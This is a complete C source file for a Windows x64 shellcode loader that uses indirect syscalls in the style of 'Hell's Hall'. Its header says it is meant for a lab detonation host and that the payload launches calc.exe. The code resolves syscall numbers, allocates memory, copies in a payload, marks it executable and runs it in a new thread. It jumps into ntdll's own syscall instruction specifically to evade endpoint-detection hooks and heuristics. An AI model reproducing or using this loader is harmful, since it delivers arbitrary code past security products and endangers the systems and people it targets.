/* ===========================================================================
 * loader.c - INDIRECT-syscall shellcode loader (x64, Windows)
 * ---------------------------------------------------------------------------
 * Same end-to-end behaviour as Sample1: five NT gates -> RW alloc -> copy ->
 * RX flip -> NtCreateThreadEx -> calc.exe.
 *
 * The difference is HOW the syscalls are issued. Modelled on NUL0x4C/mrd0x
 * "Hell's Hall":
 *
 *   SET_SYSCALL(gate);          // loads SSN + a `syscall` address into globals
 *   RunSyscall(args...);        // mov r10,rcx; mov eax,[SSN]; jmp [gadget]
 *
 * `syscall` reads its index from EAX and the trampoline jumps into ntdll's own
 * `0F 05`, so the instruction retires with RIP inside ntdll.dll - defeating a
 * hook on the Nt* prologue and any "syscall from non-module memory" heuristic.
 *
 * Sample1, by contrast, executes `syscall` inline from a private heap buffer.
 *
 * Lab use only: CADMUS-MARE07 detonation host.
 * ======================================================================== */
#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include "hellsgate.h"
#include "payload.h"

/* ---- memory constants (raw values, no header dependency) ---------------- */
#define MEM_COMMIT_RESERVE_  0x3000u
#define PAGE_READWRITE_      0x04u
#define PAGE_EXECUTE_READ_   0x20u
#define THREAD_ALL_ACCESS_   0x1FFFFFu

/* ---- the resolved gates ------------------------------------------------- */
static NT_SYSCALL g_NtAlloc, g_NtProtect, g_NtCreateThread, g_NtWait, g_NtClose;

/* Load SSN + trampoline address for the next call. */
#define SET_SYSCALL(g)  SetSSn((g).dwSSn, (g).pSyscallInstAddress)

/* RunSyscall is variadic in practice: the Nt* prototype's argument registers
 * pass straight through to the syscall, so declare it per-gate. */
typedef NTSTATUS (NTAPI *pNtAllocateVirtualMemory)(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI *pNtWaitForSingleObject)(HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI *pNtClose)(HANDLE);

int main(void)
{
    printf("[*] payload: %u bytes\n", (unsigned)PAYLOAD_LEN);

    /* ---- resolve the five gates ---------------------------------------- */
    struct { const char *name; NT_SYSCALL *slot; } gates[] = {
        { "NtAllocateVirtualMemory", &g_NtAlloc },
        { "NtProtectVirtualMemory",  &g_NtProtect },
        { "NtCreateThreadEx",        &g_NtCreateThread },
        { "NtWaitForSingleObject",   &g_NtWait },
        { "NtClose",                 &g_NtClose },
    };
    const size_t n_gates = sizeof(gates) / sizeof(gates[0]);

    for (size_t i = 0; i < n_gates; i++) {
        if (!FetchNtSyscall(gates[i].name, gates[i].slot)) {
            printf("[-] %s: could not resolve SSN + syscall instruction\n",
                   gates[i].name);
            fflush(stdout);
            return 1;
        }
        printf("[+] %-32s SSN=0x%03lX  ntdll=0x%p  syscall=0x%p\n",
               gates[i].name,
               (unsigned long)gates[i].slot->dwSSn,
               gates[i].slot->pSyscallAddress,
               gates[i].slot->pSyscallInstAddress);
    }

    /* ---- allocate RW, copy, flip to RX --------------------------------- */
    PVOID  base = NULL;
    SIZE_T size = PAYLOAD_LEN;
    NTSTATUS st;

    SET_SYSCALL(g_NtAlloc);
    st = ((pNtAllocateVirtualMemory)(void *)RunSyscall)(
            (HANDLE)-1, &base, 0, &size, MEM_COMMIT_RESERVE_, PAGE_READWRITE_);
    if (st < 0 || !base) {
        printf("[-] NtAllocateVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RW region @ %p (%zu bytes)\n", base, (size_t)size);

    for (SIZE_T i = 0; i < PAYLOAD_LEN; i++)
        ((PBYTE)base)[i] = payload[i];

    PVOID  prot_addr = base;
    SIZE_T prot_len  = PAYLOAD_LEN;
    ULONG  old_prot  = 0;

    SET_SYSCALL(g_NtProtect);
    st = ((pNtProtectVirtualMemory)(void *)RunSyscall)(
            (HANDLE)-1, &prot_addr, &prot_len, PAGE_EXECUTE_READ_, &old_prot);
    if (st < 0) {
        printf("[-] NtProtectVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RX region @ %p (old prot 0x%lX)\n", base, (unsigned long)old_prot);

    HANDLE hThread = NULL;
    SET_SYSCALL(g_NtCreateThread);
    st = ((pNtCreateThreadEx)(void *)RunSyscall)(
            &hThread, THREAD_ALL_ACCESS_, NULL, (HANDLE)-1,
            base, NULL, 0, 0, 0, 0, NULL);
    if (st < 0 || !hThread) {
        printf("[-] NtCreateThreadEx: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] thread %p created\n", hThread);

    SET_SYSCALL(g_NtWait);
    ((pNtWaitForSingleObject)(void *)RunSyscall)(hThread, FALSE, NULL);

    SET_SYSCALL(g_NtClose);
    ((pNtClose)(void *)RunSyscall)(hThread);

    printf("[+] done\n");
    return 0;
}
